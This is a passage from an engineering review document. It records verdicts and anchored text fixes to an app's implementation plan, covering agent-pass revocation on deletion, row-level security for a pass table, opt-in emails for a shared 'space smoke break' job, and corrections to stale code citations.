  4. (Dropped to avoid a double edit: JR2B-16 fix 2 replaces this tombstone sentence and adds `mirrorMemoryItems` and the Spaces writers.)
  5. anchor «and the user's `office_feed` row (which revokes its feed token) included.» → replace with «and the user's `office_feed` row included; every `office_agent_pass` of the user is revoked first, because passes are keyed by the user and survive the instance (`prisma/schema.prisma:1572-1589`), and the user's shared items leave every space collection (6.7's Spaces paragraph).»
  6. anchor «8. Delete the Postgres rows, including `User`, `Account`, `Session` and `office_feed`.» → replace with «8. Delete the Postgres rows, including `User`, `Account`, `Session`, `office_feed` and `office_agent_pass`.»
  7. anchor «`office_feed`, one row per user: the feed token's sha256 and the latest pushed snapshot (`0f9097f`)» → replace with «`office_feed`, one row per user: the latest pushed snapshot (`0f9097f`); its token columns moved to `office_agent_pass` in `20261029090000_office_spaces`»
  8. anchor «the Office feed's lookup by token hash (`src/app/api/office/feed/route.ts`, `src/server/office/ingest-feed.ts`);» → replace with «the agent-pass lookup by token hash (`authenticateAgentPass`, `src/server/office/agent-pass.ts:63-74`) for the feed route (`src/app/api/office/feed/route.ts`, `src/server/office/ingest-feed.ts`), which switches to the tenant client once the pass resolves the user;» (JR2B-15 fix 2 adds the memory route and the Spaces paths to the same list.)
  9. anchor «and the user's `office_feed` row, which revokes its feed token;» → replace with «and the user's `office_feed` row, every `office_agent_pass` of the user revoked;»
  10. anchor «`feed-token.ts`, `ingest-feed.ts`), `src/app/api/office/feed/route.ts`, `office_feed`, the `office_status` tool» → replace with «`feed-token.ts`, `agent-pass.ts`, `ingest-feed.ts`, `memory-ingest.ts`), `src/app/api/office/feed/route.ts`, `src/app/api/office/memory/route.ts`, `office_feed`, `office_agent_pass`, the `office_status` tool»
  11. anchor «`office_feed` under RLS and in deletion (WP14, WP11);» → replace with «`office_feed` and `office_agent_pass` under RLS and in deletion, passes revoked (WP14, WP11);»
  12. anchor «the feed's `office_*` documents tainted and under the tombstone (WP5, WP11); a limiter on the feed route (WP0);» → replace with «the feed's `office_*` documents tainted and under the tombstone (WP5, WP11); limiters on the feed and memory routes keyed per user (WP0; the feed has 5 s per pass today, `agent-pass.ts:91-101`, the memory route none);»
  13. anchor «the Bot Office feed and its token, Assistant settings)» → replace with «the Bot Office feed snapshot and the user's agent passes (revoked), Assistant settings)»
  14. anchor «| `office_feed` | `office-feed:<hashOfficeToken(token)>` | 60 per 10 min (proposed) |» → replace the whole line with «| `office_feed` | `office-feed:<userId>` (a user can hold several passes) | 60 per 10 min (proposed); today 5 s per pass (`src/server/office/agent-pass.ts:91-101`) | `src/app/api/office/feed/route.ts:16-26`, before `ingestFeedPush`: each push is up to 1 MB, a HydraDB write on the deployment key and a mirror into every space with a sharing seat |» (JR2B-22 fix 1 adds the `office_memory` and `space_smoke_break_now` rows.)
  15. anchor «- `generate_image` gets a per-instance daily cap.» → insert after, as a new bullet on the next line: «- The Bot Office feed and memory routes are limited per user, not per pass (`office-feed:<userId>`, `office-memory:<userId>`, WP0), and a user holds at most 10 live agent passes (`src/server/api/routers/office/createAgentPass.ts:8-15`).»
  16. anchor «the user's `office_feed` row (its pushed snapshot and its feed token, which then stops authenticating)» → replace with «the user's `office_feed` row (its pushed snapshot) with every `office_agent_pass` of the user revoked, so no outside agent writes into the account afterwards»
  17. (Dropped to avoid a double edit: JR2B-16 fix 3 appends `mirrorMemoryItems` and the Spaces writers to this WP11 list; its citations are marked `at bb9c90c` and stay correct.)
  18. anchor «deletes the user's `office_feed` row (keyed by the user, so the instance cascade misses it and its feed token would keep authenticating; `prisma/schema.prisma:1382-1403` at `bb9c90c`;» → replace with «deletes the user's `office_feed` row and revokes every `office_agent_pass` of the user (both keyed by the user, so the instance cascade misses them and the passes would keep authenticating; `prisma/schema.prisma:1390-1414`, `:1572-1589`;»
  19. anchor «the Bot Office feed's lookups by token hash (`src/app/api/office/feed/route.ts`, `src/server/office/ingest-feed.ts`, at `bb9c90c`)» → replace with «the agent-pass lookups by token hash (`src/server/office/agent-pass.ts`, `src/app/api/office/feed/route.ts`, `src/server/office/ingest-feed.ts`, `src/app/api/office/memory/route.ts`, `src/server/office/memory-ingest.ts`), each switching to the tenant client once the pass resolves the user, and the Spaces files (8.2.3)»
  20. anchor «and the instance and the user's `office_feed` row (which revokes the Bot Office feed token) are deleted, keeping the login.» → replace with «and the instance and the user's `office_feed` row are deleted and every `office_agent_pass` of the user is revoked, keeping the login.»
  21. anchor «Bot Office feed push, smoke-break job and HydraDB write refuses the instance» → replace with «Bot Office feed or memory push (every agent pass of the user is revoked here), smoke-break or space smoke-break job and HydraDB write refuses the instance»
  22. anchor «the Bot Office's `office_feed` row (its feed token and pushed snapshot, `prisma/schema.prisma:1382-1403` at `bb9c90c`)» → replace with «the Bot Office's `office_feed` row (its pushed snapshot) and `office_agent_pass` rows (`prisma/schema.prisma:1390-1414`, `:1572-1589`), and the user's space memberships and owned spaces once the Spaces step (6.7's Spaces paragraph, step 7a) has run»
  23. anchor «then deletes the instance and the user's `office_feed` row and keeps the user.» → replace with «then deletes the instance and the user's `office_feed` row, revokes the user's agent passes and keeps the user.»
  24. anchor «`src/app/api/office/feed/route.ts` (the push and its `after()` mirror, `:31-45` at `bb9c90c`)» → replace with «`src/app/api/office/feed/route.ts` (the push and its `after()` mirrors, `:34-56`) and `src/app/api/office/memory/route.ts` (`:29-36`)»


#### JR2A-17: Spaces outlive every deletion path

Covers: from F-V31-7 (Spaces half); same finding as JR2B-16 (F-SP-8)

- Verdict: MERGED into R2-B (JR2B-16), plus one complementary pointer
- Severity (judged): as JR2B-16
- Category: privacy
- Plan location: WP11 `deleteInstance` steps (5687-5695).
- What I checked: `src/server/api/routers/trustclaw/deleteInstance.ts:6-48` (no Spaces row, no space collection); `prisma/schema.prisma:1458-1567` (space rows cascade only from `User` or `OfficeSpace`; `office_space_item` has no user relation); `src/server/api/routers/office/spaces/leave.ts:8-20` (an owner cannot leave, and `routers/office/spaces/` has no delete procedure); `src/server/office/spaces/items.ts:181` (`deleteSpaceItem`); `src/server/office/spaces/smoke-break.ts:283-286` (`emailTo`). Pass revocation, the agent-pass half of F-V31-7, is JR2A-16.
- Reasoning: JR2B-16 already adds 6.7's Spaces paragraph, the Spaces writers to both tombstone lists and 11.6.6 step 7a, on the same facts. WP11's own `deleteInstance` step list, which implementers follow, still lacks the step, so one pointer is added and nothing else.
- Fix to apply:
  1. anchor «3. purge HydraDB with the instance's target (`purgeInstanceFromHydra` takes the `HydraTarget`, WP17);» → insert after, as a new step on the next line: «  3a. run the Spaces step of 6.7's Spaces paragraph: the user's shared items strict-deleted from every space collection, seats and memberships deleted, owned spaces deleted with their collections, jobs and nights after the members are told, and the user's address removed from other space nights' `emailTo`; `deleteInstance` reaches none of these rows today (`src/server/api/routers/trustclaw/deleteInstance.ts:6-48`; `prisma/schema.prisma:1458-1567`);»


#### JR2A-18: RLS has no group for `office_agent_pass`; the Spaces tables follow JR2B-15

Covers: from F-V31-2; merged: F-MEM-9 (the pass table's group, sent here by JR2B-31); the `office_space*` half is MERGED into R2-B (JR2B-15)

- Verdict: ACCEPT-MODIFIED
- Severity (judged): High
- Category: correctness / security
- Plan location: 8.2.3 4255; WP14 5769; migration 2 SQL 6640-6646.
- What I checked: plan 4253-4257 (no `office_agent_pass` and no `office_space*` table in any group); `prisma/schema.prisma:1572-1589` (`office_agent_pass.userId`, cascade from `User`); `src/server/office/agent-pass.ts:63-74` (lookup by token hash before any session), `:126-145` (revoke and list by `userId`); for Spaces, `src/server/office/spaces/load-space.ts:50-72` and `smoke-break.ts:105-146`, `:263` (cross-member reads by design).
- Reasoning: At the cutover `office_agent_pass` would either refuse every pass or pass the RLS check unprotected, the round-1 `office_feed` failure mode; a design that breaks shipped behaviour, so high. It is user-keyed, so it joins the `userId` group, with the token lookup on the system client (JR2A-16 fix 8). For the six `office_space*` tables this verdict adopts JR2B-15's membership policies (`app_space_ids()`) with cross-member reads on the system client after `requireSpaceMember`; the "system client only, no grant" row `v31.md` proposed is not applied, so the two verdicts do not conflict.
- Fix to apply:
  1. anchor «| Tenant, by `userId` | `composio_claw_instance`, `onboarding_state`, `office_feed` (`0f9097f`) |» → replace with «| Tenant, by `userId` | `composio_claw_instance`, `onboarding_state`, `office_feed` (`0f9097f`), `office_agent_pass` (`d12bb83`) |»
  2. anchor «`composio_claw_instance`, `onboarding_state` and `office_feed` (`:1382-1403` at `bb9c90c`) key on» → replace with «`composio_claw_instance`, `onboarding_state`, `office_feed` (`:1390-1414`) and `office_agent_pass` (`:1572-1589`) key on»
  3. anchor «ALTER TABLE "onboarding_state" ENABLE ROW LEVEL SECURITY;» → replace with «ALTER TABLE "office_agent_pass" ENABLE ROW LEVEL SECURITY;
CREATE POLICY "tenant_isolation" ON "office_agent_pass"
  USING ("userId" = app_user_id()) WITH CHECK ("userId" = app_user_id());
ALTER TABLE "onboarding_state" ENABLE ROW LEVEL SECURITY;»


#### JR2A-19: The space smoke break: a send from every member's Gmail, on by default, startable by any member, on the owner's keys

Covers: from F-V31-1; merged: F-V31-14 (a) and (b); same cluster as JR2B-17 (F-SP-9), whose texts this verdict adopts

- Verdict: ACCEPT-MODIFIED; the owner questions are recorded as extensions of O5 and O6 (OWNER-DECISION, no new number)
- Severity (judged): High
- Category: security (unattended outward action) / owner-decision
- Plan location: memo 31; 4.2 item 12 983; O5, O6 14063-14064; 9.1 4509, 4519; 9.4 items 1 and 9 4576, 4584; WP0 limiter table 5073; 6.6 3260; 6.9 3351; table K 3847, 3853, 3857, 6998, 7003; Appendix B 35.
- What I checked: `src/server/office/spaces/smoke-break.ts:105-146` (the owner's instance, the owner's `anthropicApiKey`, `availableBotVoices` on the owner's instance), `:230-241` (the judge with the owner's Claude voice and `JUDGE_VOICES`), `:257-272` (`sendGmail(member.userId, { to: member.user.email })` for every member with `emailIdeas`); `src/server/office/smoke-break/send-email.ts:9-38` (each member's own Composio Gmail connection); `prisma/schema.prisma:1462` (`smokeBreakEnabled` default true), `:1483` (`emailIdeas` default true); `src/server/api/routers/office/spaces/create.ts:27` (job enabled at creation); `runSmokeBreakNow.ts:12-37` (any member; with the switch off it reuses the disabled job, and when none exists it calls `syncSpaceSmokeBreakJob(spaceId, true)`, which creates an enabled nightly job, `smoke-break-job.ts:36-71`); `src/server/cron/dispatch-now.ts:9-29` ("Paused jobs stay runnable"); `src/server/cron/run-single-job.ts:329-340` (no gate and no switch check at run time); `docs/spaces-consensus.md:53`, `:67` (the panel the owner adopted chose one email per member from their own Gmail). `SMOKE_BREAK_ENABLED` exists only in the plan.
- Reasoning: Member B's click makes member C's account send mail and spends owner A's Anthropic key and the deployment's house keys; recipient and template are fixed in code, so it is not exfiltration (high, not critical). **Relation to O5 and O6: extend them, no new O.** O5's options (a code-fixed send-to-self exception, a Gmail draft, off) and O6's (the chosen model, or fixed voices behind a consent that names them) are the same options for a space night, applied per member; what is new (who may start a send from another member's account, whether the email is opt-in, whose consent and keys cover other members' content) are sub-questions of those two rows. JR2B-17 records them the same way, so this verdict adopts its memo sentence (fix 1), its 4.2 item 12 append (fix 2), its 9.1 bullet (fix 3), its O5 and O6 question texts (fixes 5 and 6) and its WP0 row (JR2B-22 fix 1), and adds only what they lack: recommendations for the two extensions, the inventories, table K and 9.4 wording, and finding 35's widening. The enabled-job fact goes into the merged Appendix B row (JR2A-25). Members shaping the night's content through shares and bot lines (taint) is MERGED into R2-B.
- Fix to apply:
  1. anchor «`systemPausedAt` and the user's pause, and counted in `outward_sends`. |» → replace with «`systemPausedAt` and the user's pause, and counted in `outward_sends`. For a space's night, the same per member, plus: the email is opt-in, asked at join (`emailIdeas` default false, `prisma/schema.prisma:1483`), and only the scheduled job and the space owner start a night, so another member's click never sends from someone else's account. |»
  2. anchor «On the hosted cloud every voice also passes O1's training filter. |» → replace with «On the hosted cloud every voice also passes O1's training filter. For a space's night: only voices every current member has consented to, else the space owner's chosen model alone; the space owner's Claude key is used only when the owner chose that voice, and the house voices count toward O2's owner budget. |»
  3. anchor «`syncSourceNow`, `prepareMeetings`, Radar's `requestDraft` and `office.runSmokeBreakNow`.» → replace with «`syncSourceNow`, `prepareMeetings`, Radar's `requestDraft`, `office.runSmokeBreakNow` and `office.spaces.runSmokeBreakNow`.»
  4. anchor «the smoke break's fixed DeepSeek and Kimi voices see memory, knowledge and Radar content |» → replace with «the smoke break's fixed DeepSeek and Kimi voices see memory, knowledge and Radar content, and each space's night sends every member's shared content to the same voices and to the space owner's Claude key (`src/server/office/spaces/smoke-break.ts:144-146`, `:230-241`) |»
  5. anchor «and the smoke break whenever they run on a house slot (`src/server/office/smoke-break/run.ts:51-61` at `bb9c90c`)» → replace with «and the smoke break and each space's night whenever they run on a house slot (`src/server/office/smoke-break/rounds.ts:36-143`, `judge.ts:22-80`; `src/server/office/spaces/smoke-break.ts:193-241`)»
  6. anchor «`MOONSHOT_API_KEY`, `OPENROUTER_API_KEY`, `DEEPSEEK_API_KEY` (`src/env.ts:73-75`)» → replace with «`MOONSHOT_API_KEY`, `OPENROUTER_API_KEY`, `DEEPSEEK_API_KEY` (`src/env.ts:80-82`)»
  7. anchor «(`src/server/cron/run-single-job.ts:250-256` at `bb9c90c`), the smoke-break branch (`:239-242`, for Assistant users;» → replace with «(`src/server/cron/run-single-job.ts:343-372`), the smoke-break branches (`:319-341`; the space night checks each member before that member's email; for Assistant users;»
  8. anchor «the smoke break of an Assistant user runs only under a provider consent (owner, O6).» → replace with «the smoke break of an Assistant user runs only under a provider consent (owner, O6), and a space night only under the consents O6 settles for it.»
  9. anchor «| No smoke-break job runs or is created; the switch's default is open (owner, O5) |» → replace with «| No `office_smoke_break` or `office_space_smoke_break` job runs or is created, and neither Free time now starts one; the switch's default is open (owner, O5) |»
  10. anchor «No smoke-break job runs or is created, for any user;» → replace with «No `office_smoke_break` or `office_space_smoke_break` job runs or is created, for any user or space;»
  11. anchor «chat continues; the smoke break's email is skipped. From Phase 2» → replace with «chat continues; the smoke break's email and the user's copy of every space night's email are skipped. From Phase 2»
  12. anchor «the smoke break's email is skipped; chat continues |» → replace with «the smoke break's email and the user's copy of every space night's email are skipped; chat continues |»
  13. anchor «the brief job, the smoke-break job, the Sources sweeper» → replace with «the brief job, the smoke-break job, the space smoke-break job (per member, before that member's email), the Sources sweeper»
  14. anchor «no gate, kill switch, ledger or consent applies |» → replace with «no gate, kill switch, ledger or consent applies. Wider since `d12bb83`: each space's night sends the same way from every member's Gmail (finding 48) |»
  Note to the lead: "finding 48" in fix 14 is R2-B's space-night row (JR2B-17 fix 7, with JR2A-25 fix 1's clause); use its final number.


#### JR2A-20: The space night reads the owner's own seats as "mine" and leaks their unshared work

Covers: from F-V31-11

- Verdict: ACCEPT
- Severity (judged): Low
- Category: privacy
- Plan location: 9.1 (no item for it).
- What I checked: `src/server/office/spaces/smoke-break.ts:137` (`loadSpaceOffice(space.ownerUserId, space.id)`); `load-space.ts:79-99` (`mine` makes the owner's seats `open`, exposing `currentTask`, `waitingOn` and `recentActivity` whatever `shareWork` says); `smoke-break/prompts.ts:8-22` (`describeOffice` puts `currentTask` and `waitingOn` into every prompt); the write-up goes to every member. JR2B-17's 9.1 bullet does not cover it.
- Reasoning: It breaks the "safe card unless `shareWork`" rule `docs/bot-office.md` promises; the owner's own data, so low.
- Fix to apply:
  1. anchor «inherits the `telegram.ts` preview fix above.» → insert after, as a new bullet on the next line: «- The space night reads every seat, the owner's included, as a non-owner would: the headline only unless `shareWork` is on (`src/server/office/spaces/smoke-break.ts:137`, `src/server/office/spaces/load-space.ts:79-99`), so the owner's unshared tasks never reach the write-up every member receives.»
  2. Appendix B row 42 (JR2A-25).


#### JR2A-21: 9.1's smoke-break items: the job fix is now one argument, and the once-a-day guard must exclude space nights

Covers: from F-V31-12

- Verdict: ACCEPT
- Severity (judged): Low
- Category: partly-shipped / correctness
- Plan location: 9.1 4519.
- What I checked: `src/server/office/load-office.ts:164-169`, `:212-213` (`ensureJob` option, `d12bb83`), `:233-239` (`loadOfficeForInstance` passes no option); callers `agent/tools/office-status.ts:20` and `smoke-break/run.ts:123`; `src/server/office/spaces/smoke-break.ts:148-157` (space nights are `office_smoke_break` rows on the owner's instance with `spaceId` set).
- Reasoning: As written, the per-`dayKey` guard would find the space night's row and skip the owner's own email.
- Fix to apply:
  1. anchor «`office_status` no longer creates its job (job creation moves out of `loadOffice`, `src/server/office/load-office.ts:34-45`, `:203-204` at `bb9c90c`);» → replace with «`office_status` no longer creates its job: `loadOfficeForInstance` (`src/server/office/load-office.ts:233-239`), which `office_status` and the smoke break call, passes `{ ensureJob: false }`, the option `d12bb83` added for Spaces (`:164-169`, `:212-213`), and job creation moves out of `loadOffice`;»
  2. anchor «(skipped when a row of that day has `emailSentAt`)» → replace with «(skipped when a row of that day with `spaceId: null` has `emailSentAt`, because space nights share the owner's instance, `src/server/office/spaces/smoke-break.ts:148-157`)»


#### JR2A-22: The Neon content inventory misses what Spaces store

Covers: from F-V31-13; same finding as JR2B-23 (F-SP-17)

- Verdict: MERGED into R2-B (JR2B-23)
- Severity (judged): Low
- Category: privacy (storage rule)
- Plan location: 8.1 4104.
- What I checked: `src/server/office/spaces/bot-lines.ts:69`, `:116`; `items.ts:68`; `agent/tools/space-search.ts:65`; `smoke-break.ts:280-286`; `prisma/schema.prisma:1517-1567`.
- Reasoning: JR2B-23 replaces the same 8.1 sentence with the same columns and the space nights; it states the query as never stored (its JR2B-6 removes it from the log), which is the target state. Applying a second text to the same anchor would conflict, so none is given here.
- Fix to apply: none here (JR2B-23 fix 1).


#### JR2A-23: Stale v3.1 facts: the smoke-break refactor, the fourth `CronJob.kind`, `CronJob.spaceId`, counts and citations

Covers: from F-V31-16 (rows not covered above); merged: F-SP-18

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Low
- Category: correctness
- Plan location: per item.
- What I checked: `git diff --stat bb9c90c..485cbf6` for the cited files; `prisma/schema.prisma:656-692` (CronJob; `kind` `:663`, `spaceId` `:665`), `:697-716` (CronRun); `src/server/office/smoke-break/run.ts:64-83` (voices), `:236-282` (email and Telegram, the Telegram line `:277-282`), `:358-381` (`smoke_*`); `rounds.ts:36-143`; `judge.ts:22-80`; `job.ts:12-13`; `src/server/office/spaces/smoke-break-job.ts:13-14`, `:16-74`; `run-single-job.ts:319-341`, `:349-359`, `:362`, `:590-615`; `agent/tools/index.ts:66-67`, `:72-92`, `:84-86`, `:113-124`; `agent/setup.ts:607-638`; `load-office.ts:32-44`, `:141-146`; 23 files call `after()` at `485cbf6` (22 at `bb9c90c`), and neither Office route sets `maxDuration`; `prisma/migrations/` ends with `20261029090000_office_spaces`, `20261029110000_office_memory_ingest`; `sendGmail`'s importers are `smoke-break/run.ts` and `spaces/smoke-break.ts`. I did not adopt rows whose content is a taint or tool-policy classification (103, 2415-2416, 4581, 5315, 6839, 6844, 10851: R2-B) or the `gb_*` export rows 9339 and 9699 (JR2B-29). Where JR2B-1, JR2B-3, JR2B-17 or JR2B-24 already edit an anchor, the fix here is dropped and says so.
- Reasoning: Citations into seven moved files and four kind lists are work-package inputs; wrong anchors cost every implementer. "nineteen more" depends on how many Appendix B rows both judges add, so the lead sets that count.
- Fix to apply:
  1. (Dropped to avoid a double edit: JR2B-17 fix 1 replaces the memo's line-31 sentence with the two smoke breaks' emails; the lead also updates that line's "nineteen more" to the final count of Appendix B rows after `b949c5a`.)
  2. anchor «They run behind the same gate, ledger, runner and strict deletes as Gmail's, and like Gmail's they carry no taint and ask no consent.» → insert after, as a new bullet on the next line: «- after `bb9c90c`, at `485cbf6` (2026-11-03): QStash in production (`40c06de`..`485cbf6`): every job fire at its minute through `/api/cron/qstash`, and the chat, cron and Telegram segment handoffs published through QStash with the `CRON_SECRET` bearer forwarded (`147d95d`, `src/server/clients/qstash.ts:172-186`); jobs that finish long runs, a per-account cron queue and a 23-hour sweep lookahead on Vercel without QStash or the worker (`d04bbb9`, `src/server/cron/dispatch.ts:17-100`); Stop through a database stop marker without Redis (`ce4b1d5`); scheduled runs that load only their own answered turns (`e6df571`, `2e517a6`); memory on every run unless the request opts out (`f47bcbb`, `agent/memory-opt-out.ts`); Spaces, a shared brain for a few people with a HydraDB collection per space, `space_search`, a send check after a space read and a nightly space smoke break that emails every member from their own Gmail (`d12bb83`, `087c378`, `src/server/office/spaces/`); agent passes that replace the feed token (`src/server/office/agent-pass.ts`); outside agents pushing items into the owner's collection as `gb_*` documents (`fea0124`, `705dd4d`, `src/app/api/office/memory/route.ts`); and the SDR scheduled tasks (`01ce285`..`5769293`, `docs/sdr-tasks.md`).»
  3. anchor «(`src/server/office/smoke-break/roster.ts:11-39`, `run.ts:57-61`, `context.ts:109-190`; O6)» → replace with «(`src/server/office/smoke-break/roster.ts:11-39`, `judge.ts:22-26`, `run.ts:64-83`, `context.ts:101`; O6); since `d12bb83` each space's night also sends every member's shared content to the same voices and to the space owner's Claude key (`src/server/office/spaces/smoke-break.ts:144-146`; O6)»
  4. anchor «(the nightly Bot Office smoke break included, `src/server/office/smoke-break/run.ts:51-61`)» → replace with «(the nightly Bot Office smoke break and each space's night included, `src/server/office/smoke-break/rounds.ts:36-143`, `judge.ts:22-80`, `run.ts:64-83`), the deployment's HydraDB key for `POST /api/office/memory` pushes»
  5. anchor «`radar_competitors` and `radar_search` (`setup.ts:581-591`, `tools/index.ts:93-104`).» → replace with «`radar_competitors` and `radar_search` (`setup.ts:628-638`, `tools/index.ts:113-124`).» (The `office_status` citation and the `space_search` clause on this line are JR2B-1 fix 8.)
  6. anchor «`knowledge_ingest` and `knowledge_add_url` stay (`agent/tools/index.ts:46-62`).» → replace with «`knowledge_ingest` and `knowledge_add_url` stay (`agent/tools/index.ts:72-92`); since `f47bcbb` `memory_save` and `memory_search` drop for a request that opts out of memory (`agent/memory-opt-out.ts`).»
  7. anchor «(`setup.ts:586-591`, `tools/index.ts:93-104`, at `bb9c90c`).» → replace with «(`setup.ts:628-638`, `tools/index.ts:113-124`).» (The `space_search` clause on this line is JR2B-1 fix 9.)
  8. anchor «**Model.** `CronJob` (`prisma/schema.prisma:636-670`) is recurring only: a `kind` string (`agent`, `assistant_brief` or, since `70524d0`, `office_smoke_break`; `:641`),» → replace with «**Model.** `CronJob` (`prisma/schema.prisma:656-692`) is recurring only: a `kind` string (`agent`, `assistant_brief`, since `70524d0` `office_smoke_break`, and since `d12bb83` `office_space_smoke_break` with `spaceId` set, `:663`, `:665`),»
  9. anchor «`CronRun` (`:672-692`) keeps a free-text status,» → replace with «`CronRun` (`:697-716`) keeps a free-text status,»
  10. anchor «by `syncSmokeBreakJob` (`src/server/office/smoke-break/job.ts:12`, `:28-73`) from the first Office load» → append at the end of the line containing it: « Since `d12bb83` `syncSpaceSmokeBreakJob` (`src/server/office/spaces/smoke-break-job.ts:16-74`) also creates one job per space on the space owner's instance, from space creation, the space's settings and any member's Free time now.»
  11. anchor «(`src/server/api/routers/office/runSmokeBreakNow.ts:17-33` → `src/server/cron/dispatch-now.ts:13-55`, at `bb9c90c`).» → replace with «(`src/server/api/routers/office/runSmokeBreakNow.ts:17-33` → `src/server/cron/dispatch-now.ts:13-55`, at `bb9c90c`), and a space's Free time now, open to any member and runnable while the space's switch is off (`src/server/api/routers/office/spaces/runSmokeBreakNow.ts:14-38`).»
  12. anchor «Since the Bot Office the per-instance collection also holds three document kinds with no taint tag» → replace with «Since the Bot Office the per-instance collection also holds four document kinds with no taint tag»
  13. anchor «and `smoke_<id>` (`office_smoke_break`, `src/server/office/smoke-break/run.ts:482-497`).» → replace with «and `smoke_<id>` (`office_smoke_break`, `src/server/office/smoke-break/run.ts:358-381`), and since `fea0124` `gb_<hash>` items that outside agents push (`src/server/office/memory-documents.ts:23-60`). Since `d12bb83` each space has its own collection, `<prefix>space_<spaceId>` (`src/server/office/spaces/access.ts:90-107`).»
  14. (Dropped: JR2B-1 fix 10 inserts the `space_search` row into this table.)
  15. anchor «and the Bot Office smoke break (nightly per instance, and on demand through `office.runSmokeBreakNow`) have no limits,» → replace with «the Bot Office smoke break (nightly per instance, and on demand through `office.runSmokeBreakNow`), each space's night (nightly per space, and on demand by any member through `office.spaces.runSmokeBreakNow`) and `POST /api/office/memory` (no interval, `src/server/office/memory-ingest.ts:41-43`) have no limits,»
  16. anchor «Twenty-two files call `after()` from `next/server` at `bb9c90c`, among them the Bot Office feed, which mirrors pushed bots into HydraDB» → replace with «Twenty-three files call `after()` from `next/server` at `485cbf6`, among them the memory route (`src/app/api/office/memory/route.ts:29-36`, no `maxDuration`) and the Bot Office feed, which mirrors pushed bots into HydraDB and their lines into spaces»; and anchor «(`src/app/api/office/feed/route.ts:31-45`) and sets no `maxDuration`.» → replace with «(`src/app/api/office/feed/route.ts:34-56`) and sets no `maxDuration`.»
  17. anchor «the Bot Office smoke break sends memory, knowledge and Radar content to DeepSeek and Kimi nightly with no consent |» → replace with «the Bot Office smoke break sends memory, knowledge and Radar content to DeepSeek and Kimi nightly with no consent, and each space's night sends every member's shared content to the same voices and the space owner's Claude key |»
  18. anchor «the Bot Office smoke break sends one email a night as the user outside any mode (`src/server/office/smoke-break/send-email.ts:27`, at `bb9c90c`) |» → replace with «the Bot Office smoke break sends one email a night as the user outside any mode, and each space's night one from every member's own Gmail (`src/server/office/smoke-break/send-email.ts:27`; `src/server/office/spaces/smoke-break.ts:257-272`) |»
  19. anchor «(`src/server/office/load-office.ts:31-45`, `:203-204`)» → replace with «(`src/server/office/load-office.ts:32-44`, `:212-213`, reached by `office_status` through `loadOfficeForInstance`, `:233-239`)»
  20. (Dropped: JR2B-3 fix 2 and JR2B-17 fix 2 anchor on this citation; it stays as written.)
  21. anchor «no Bot Office smoke-break job runs or is created (4.2 item 12)» → replace with «no `office_smoke_break` or `office_space_smoke_break` job runs or is created (4.2 items 12 and 13)»
  22. anchor «so at the 14:00 UTC sweep on Hobby (`job.ts:7-10`)» → replace with «so through QStash at 04:00 local in production since 2026-10-30, and at the 14:00 UTC sweep only on Vercel without QStash (`job.ts:7-10`)»
  23. anchor «`run-single-job.ts:236-242` (at `bb9c90c`) hands it to `runSmokeBreakJob` (`:422-451`)» → replace with «`run-single-job.ts:319-328` hands it to `runSmokeBreakJob` (`:590-615`)»
  24. anchor «| no Assistant gate or kill switch applies today (4.2 item 12) |» → insert after the whole line, as a new table row: «| The space smoke break (since `d12bb83`; one per space, enabled when the space is created) | its `CronJob(kind="office_space_smoke_break", spaceId)` on the space owner's instance at 04:30 in the owner's timezone (`src/server/office/spaces/smoke-break-job.ts:13-14`, `:16-74`), through the same paths; any member's Free time now (`src/server/api/routers/office/spaces/runSmokeBreakNow.ts:14-38`), also while the space's switch is off | the cron runner, not as an agent run: `run-single-job.ts:329-340` hands it to `runSmokeBreakJob` with `runSpaceSmokeBreak` (`src/server/office/spaces/smoke-break.ts:100-300`) | no gate, kill switch or limiter applies; it emails every member from their own Gmail (4.2 item 12) |»
  25. anchor «the runner runs in the Assistant thread (`run-single-job.ts:251-257` at `bb9c90c`).» → replace with «the runner runs in the Assistant thread (`run-single-job.ts:349-359`).»
  26. anchor «marks the Bot Office smoke break; it is not an agent run: `run-single-job.ts:236-242` hands it to `runSmokeBreakJob` (`:422-451`), which settles the lock and the run row itself.» → replace with «marks the Bot Office smoke break, and since `d12bb83` a fourth, `office_space_smoke_break` (`src/server/office/spaces/smoke-break-job.ts:13`), marks a space's night on the space owner's instance with `CronJob.spaceId` set (`prisma/schema.prisma:663-665`); neither is an agent run: `run-single-job.ts:319-341` hands them to `runSmokeBreakJob` (`:590-615`), which settles the lock and the run row itself.»
  27. anchor «`CronJob.kind` is a string defaulting to `agent` (`prisma/schema.prisma:641`, migration `20261021233000_cron_job_kind`)» → replace with «`CronJob.kind` is a string defaulting to `agent` (`prisma/schema.prisma:663`, migration `20261021233000_cron_job_kind`)»
  28. anchor «so the brief and smoke-break jobs are never listed, counted or deleted by it» → replace with «so the brief, smoke-break and space smoke-break jobs (the last on a space owner's instance) are never listed, counted or deleted by it»
  29. anchor «a hidden marker row instead of the visible `<scheduled-task>` prompt (`run-single-job.ts:249`)» → replace with «a hidden marker row instead of the visible `<scheduled-task>` prompt (`run-single-job.ts:362`)»
  30. anchor «Then it never sees, counts or deletes the brief job or the smoke-break job;» → replace with «Then it never sees, counts or deletes the brief job, the smoke-break job or a space smoke-break job;»
  31. anchor «the Bot Office smoke break does not, because it calls fixed house slots (`src/server/office/smoke-break/roster.ts:11-39`, `run.ts:57-61` at `bb9c90c`).» → replace with «the Bot Office smoke break and each space's night do not, because they call fixed house slots (`src/server/office/smoke-break/roster.ts:11-39`, `judge.ts:22-26`, `run.ts:64-83`; `src/server/office/spaces/smoke-break.ts:144-146`).»
  32. anchor «`CronJob.kind` String (`agent`, `assistant_brief` or `office_smoke_break`, `src/server/office/smoke-break/job.ts:12`, `70524d0`;» → replace with «`CronJob.kind` String (`agent`, `assistant_brief`, `office_smoke_break`, `src/server/office/smoke-break/job.ts:12`, `70524d0`, or `office_space_smoke_break` with `CronJob.spaceId`, `d12bb83`;»
  33. anchor «| `CronJob.kind` | `agent assistant_brief office_smoke_break` | `task_routine` (Phase 2) |» → replace with «| `CronJob.kind` | `agent assistant_brief office_smoke_break office_space_smoke_break` | `task_routine` (Phase 2) |»
  34. anchor «`CronJob.kind` (`agent`, `assistant_brief` or `office_smoke_break`, `:641`; the third since `70524d0`, `src/server/office/smoke-break/job.ts:12`);» → replace with «`CronJob.kind` (`agent`, `assistant_brief`, `office_smoke_break` or `office_space_smoke_break`, `:663`; the third since `70524d0`, `src/server/office/smoke-break/job.ts:12`, the fourth since `d12bb83`, `src/server/office/spaces/smoke-break-job.ts:13`);»
